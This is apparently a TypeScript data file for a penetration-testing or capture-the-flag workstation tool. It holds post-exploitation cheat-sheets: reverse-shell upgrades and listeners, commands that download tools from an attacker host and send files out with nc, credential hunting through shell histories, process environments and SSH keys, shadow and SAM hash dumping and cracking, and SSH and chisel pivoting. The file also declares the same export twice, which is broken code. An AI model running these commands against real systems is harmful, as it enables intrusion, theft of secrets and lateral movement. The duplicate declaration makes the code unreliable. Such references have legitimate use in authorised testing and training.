import type { WorkstationItem } from "../types";

/**
 * Situational cheat-sheets: the things you reach for the moment you land a shell.
 */

const ttyUpgrade: WorkstationItem = {
  id: "tty-upgrade",
  name: "TTY Upgrade",
  category: "Cheat-sheets",
  summary: "Turn a dumb reverse shell into a fully interactive terminal.",
  kind: "snippets",
  snippets: [
    { id: "python", label: "1. Spawn PTY (python3)", command: "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'", explain: "Upgrades to a pseudo-terminal." },
    { id: "python2", label: "1. Spawn PTY (python)", command: "python -c 'import pty; pty.spawn(\"/bin/bash\")'" },
    { id: "script", label: "1. Spawn PTY (script)", command: "script -qc /bin/bash /dev/null", explain: "When python is unavailable." },
    { id: "bg", label: "2. Background shell", command: "export TERM=xterm", explain: "Then press Ctrl+Z to background it." },
    { id: "stty", label: "3. Raw mode (run locally)", command: "stty raw -echo; fg", explain: "Run in YOUR terminal after Ctrl+Z, then press Enter twice." },
    { id: "resize", label: "4. Fix size", command: "stty rows 38 columns 116", explain: "Match your terminal dimensions." },
    {
      id: "rlwrap",
      group: "Listeners with a real PTY",
      label: "rlwrap listener",
      command: "rlwrap nc -lvnp {LPORT}",
      explain: "Catch your next shell with rlwrap — instant arrow keys and history, no upgrade dance needed.",
      newTab: true,
    },
    {
      id: "socat-listen",
      label: "socat full-PTY listener",
      command: "socat FILE:`tty`,RAW,ECHO=0 TCP-LISTEN:{LPORT}",
      explain: "Pair with the socat reverse shell payload for a fully interactive session straight away.",
      newTab: true,
    },
  ],
};

const fileTransfer: WorkstationItem = {
  id: "file-transfer",
  name: "File Transfer",
  category: "Cheat-sheets",
  summary: "Move tools and loot between your box and the target.",
  kind: "snippets",
  snippets: [
    { id: "http-server", label: "Serve cwd (python3)", command: "python3 -m http.server {FILEPORT}", explain: "Host files from your box. Files are then at http://{LHOST}:{FILEPORT}/{FILE}.", newTab: true },
    { id: "wget", label: "Download (wget)", command: "wget http://{LHOST}:{FILEPORT}/{FILE} -O /tmp/{FILE}" },
    { id: "curl", label: "Download (curl)", command: "curl http://{LHOST}:{FILEPORT}/{FILE} -o /tmp/{FILE}" },
    { id: "certutil", label: "Download (Windows certutil)", command: "certutil -urlcache -f http://{LHOST}:{FILEPORT}/{FILE} {FILE}" },
    { id: "ps-download", label: "Download (PowerShell)", command: "powershell -c \"Invoke-WebRequest -Uri http://{LHOST}:{FILEPORT}/{FILE} -OutFile {FILE}\"" },
    { id: "nc-send", label: "Send with nc (receiver)", command: "nc -lvnp {FILEPORT} > {FILE}", newTab: true },
    { id: "nc-recv", label: "Send with nc (sender)", command: "nc {LHOST} {FILEPORT} < {FILE}" },
    { id: "scp", label: "SCP", command: "scp {FILE} {USER}@{RHOST}:/tmp/{FILE}" },
    { id: "b64-enc", label: "Base64 encode (source)", command: "base64 {FILE} | tr -d '\\n'", explain: "Copy the output, then decode on the target." },
    { id: "b64-dec", label: "Base64 decode (target)", command: "echo <base64> | base64 -d > {FILE}", runnable: false },
  ],
};

const enumeration: WorkstationItem = {
  id: "enumeration",
  name: "Host Enumeration",
  category: "Cheat-sheets",
  summary: "First-look enumeration once you have any foothold.",
  kind: "snippets",
  snippets: [
    { id: "os", label: "OS / kernel", command: "uname -a; cat /etc/os-release 2>/dev/null" },
    { id: "users", label: "Users with shells", command: "grep -vE 'nologin|false' /etc/passwd" },
    { id: "network", label: "Network config", command: "ip a; ip route; cat /etc/hosts" },
    { id: "listening", label: "Listening services", command: "ss -tulpn 2>/dev/null || netstat -tulpn 2>/dev/null" },
    { id: "arp", label: "Neighbours (ARP)", command: "ip neigh; arp -a 2>/dev/null" },
    { id: "mounts", label: "Mounts / fstab", command: "mount; cat /etc/fstab" },
    { id: "interesting", label: "Config files", command: "find / -name '*.conf' -o -name '*.config' 2>/dev/null | head -n 50" },
    { id: "keys", label: "SSH keys", command: "find / -name 'id_rsa' -o -name 'id_ed25519' 2>/dev/null" },
  ],
};

const lootHunting: WorkstationItem = {
  id: "loot-hunting",
  name: "Loot & Flag Hunting",
  category: "Cheat-sheets",
  summary: "Find flags, configs, keys, histories, archives and crackable hashes. Driven by FILE in the Context bar.",
  kind: "snippets",
  snippets: [
    {
      id: "find-name",
      group: "Search (driven by FILE)",
      label: "Search by name",
      command: "find / -iname '*{FILE}*' 2>/dev/null",
      explain: "Set FILE in the Context bar (e.g. flag, user.txt, secret, .pem).",
    },
    {
      id: "find-exact",
      label: "Exact filename match",
      command: "find / -name '{FILE}' -type f 2>/dev/null",
    },
    {
      id: "find-details",
      label: "Search with permissions & size",
      command: "find / -iname '*{FILE}*' -exec ls -la {} + 2>/dev/null",
    },
    {
      id: "find-fast",
      label: "Fast search (common dirs)",
      command: "find /home /root /var/www /tmp /opt -iname '*{FILE}*' 2>/dev/null",
      explain: "Checks common loot locations without scanning the entire disk.",
    },
    {
      id: "grep-content",
      label: "Search inside file contents",
      command: "grep -rn '{FILE}' /home /var/www /opt /etc 2>/dev/null | head -n 50",
      explain: "Set FILE to a keyword like flag{, password, or API_KEY.",
    },
    {
      id: "recent-files",
      label: "Recently modified (last 60m)",
      command: "find / -mmin -60 -type f 2>/dev/null | grep -vE '/proc/|/sys/'",
      explain: "Catches files the box builder created or modified last.",
    },
    {
      id: "config-loot",
      group: "Credentials & configs",
      label: "App config files",
      command: "find / -type f \\( -name '.env' -o -name 'wp-config.php' -o -name 'config.php' -o -name 'settings.py' -o -name 'database.yml' \\) 2>/dev/null",
      explain: "Where database passwords and app secrets usually live.",
    },
    {
      id: "ssh-keys",
      label: "SSH keys & authorized_keys",
      command: "find / -type f \\( -name 'id_rsa' -o -name 'id_ed25519' -o -name 'authorized_keys' \\) 2>/dev/null",
    },
    {
      id: "all-history",
      label: "All users' shell history",
      command: "cat /root/.*_history /home/*/.*_history 2>/dev/null",
    },
    {
      id: "env-secrets",
      label: "Environment & process secrets",
      command: "env; cat /proc/*/environ 2>/dev/null | tr '\\0' '\\n' | sort -u",
      explain: "Cloud keys, tokens and DB URLs often leak in environment variables.",
    },
    {
      id: "unshadow",
      group: "Hash cracking prep",
      label: "Linux /etc/shadow (unshadow)",
      command: "unshadow passwd shadow > hashes.txt && john hashes.txt",
      explain: "Grab /etc/passwd and /etc/shadow first. Hashcat mode: -m 1800 ($6$), -m 500 ($1$), -m 3200 ($2y$).",
    },
    {
      id: "sam-dump",
      label: "Windows SAM + SYSTEM",
      command: "impacket-secretsdump -sam sam.bak -system system.bak LOCAL",
      explain: "Extracts NTLM hashes offline (crack with hashcat -m 1000).",
    },
    {
      id: "ssh2john",
      label: "SSH key passphrase",
      command: "ssh2john {FILE} > ssh.hash && john ssh.hash",
      explain: "Set FILE to the looted private key filename.",
    },
    {
      id: "archive-list",
      group: "Archives",
      label: "List archive contents",
      command: "unzip -l {FILE} 2>/dev/null || 7z l {FILE}",
      explain: "Inspect contents before trying to crack.",
    },
    {
      id: "zip2john",
      label: "Crack password-protected zip",
      command: "zip2john {FILE} > zip.hash && john zip.hash",
    },
    {
      id: "rar-7z-john",
      label: "Crack rar / 7z (reference)",
      command: "rar2john <file.rar> > hash.txt   # or 7z2john <file.7z> > hash.txt",
      runnable: false,
    },
    {
      id: "git-repos",
      group: "Source & backups",
      label: "Find .git repos",
      command: "find / -name '.git' -type d 2>/dev/null",
      explain: "Inside a repo, run: git log -p, git status, git stash list, git diff.",
    },
    {
      id: "backup-files",
      label: "Backup & temp files",
      command: "find / -type f \\( -name '*.bak' -o -name '*.old' -o -name '*~' \\) 2>/dev/null",
    },
    {
      id: "cred-reuse",
      group: "Reminder",
      label: "Credential reuse checklist",
      command: "# Try looted creds on: su <user>, ssh, mysql, smb, winrm, web logins",
      runnable: false,
    },
  ],
};

const pivoting: WorkstationItem = {
  id: "pivoting",
  name: "Pivoting & Tunnels",
  category: "Cheat-sheets",
  summary: "Reach internal networks through a compromised host.",
  kind: "snippets",
  snippets: [
    { id: "ssh-local", label: "SSH local forward", command: "ssh -L {LPORT}:127.0.0.1:{RPORT} {USER}@{RHOST}", explain: "Expose a target-internal port on your box." },
    { id: "ssh-dynamic", label: "SSH dynamic (SOCKS)", command: "ssh -D {LPORT} {USER}@{RHOST}", explain: "Then set proxychains to socks5 127.0.0.1 {LPORT}." },
    { id: "ssh-remote", label: "SSH remote forward", command: "ssh -R {LPORT}:127.0.0.1:{RPORT} {USER}@{LHOST}" },
    { id: "chisel-server", label: "chisel server (your box)", command: "chisel server -p {LPORT} --reverse", newTab: true },
    { id: "chisel-client", label: "chisel client (target)", command: "chisel client {LHOST}:{LPORT} R:socks" },
  ],
};

export const CHEATSHEETS: WorkstationItem[] = [ttyUpgrade, fileTransfer, enumeration, pivoting];
export const CHEATSHEETS: WorkstationItem[] = [ttyUpgrade, fileTransfer, enumeration, lootHunting, pivoting];
